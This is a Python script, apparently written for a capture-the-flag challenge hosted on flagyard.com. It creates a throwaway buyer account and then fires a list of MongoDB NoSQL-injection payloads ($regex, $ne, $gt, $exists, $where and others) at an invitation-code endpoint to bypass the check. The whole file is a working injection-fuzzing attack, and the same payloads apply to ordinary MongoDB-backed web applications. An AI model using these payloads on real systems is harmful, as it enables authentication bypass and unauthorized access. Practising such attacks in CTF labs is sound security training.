import requests
import random
import string

BASE_URL = "http://k23cb3ed9be5ca4145b79cab0f5dab33a.playat.flagyard.com"

buyer_user = f"b_{''.join(random.choices(string.ascii_lowercase, k=6))}"
buyer_pass = "pass123"

s = requests.Session()
s.post(f"{BASE_URL}/register/buyer", json={"username": buyer_user, "password": buyer_pass})
s.post(f"{BASE_URL}/login/buyer", json={"username": buyer_user, "password": buyer_pass})

nosql_invites = [
    {"invitation": {"$regex": "^.*"}},
    {"invitation": {"$regex": "^a"}},
    {"invitation": {"$regex": "^m"}},
    {"invitation": {"$regex": "^M"}},
    {"invitation": {"$regex": "^f"}},
    {"invitation": {"$regex": "^F"}},
    {"invitation": {"$regex": "^1"}},
    {"invitation": {"$regex": "^0"}},
    {"invitation": {"$ne": "invalid_code_123"}},
    {"invitation": {"$ne": ""}},
    {"invitation": {"$gt": ""}},
    {"invitation": {"$exists": True}},
    {"invitation": {"$where": "true"}},
    {"invitation": {"$where": "this.invitation.length > 0"}},
    {"invitation": {"$size": 1}},
    {"invitation": True},
    {"invitation": False},
    {"invitation": None},
]

print("=== TESTING NOSQL OPERATORS ON /buyer/invite ===")
for payload in nosql_invites:
    r = s.post(f"{BASE_URL}/buyer/invite", json=payload)
    print(f"Payload: {payload} -> Status: {r.status_code}, Body: {r.text}")
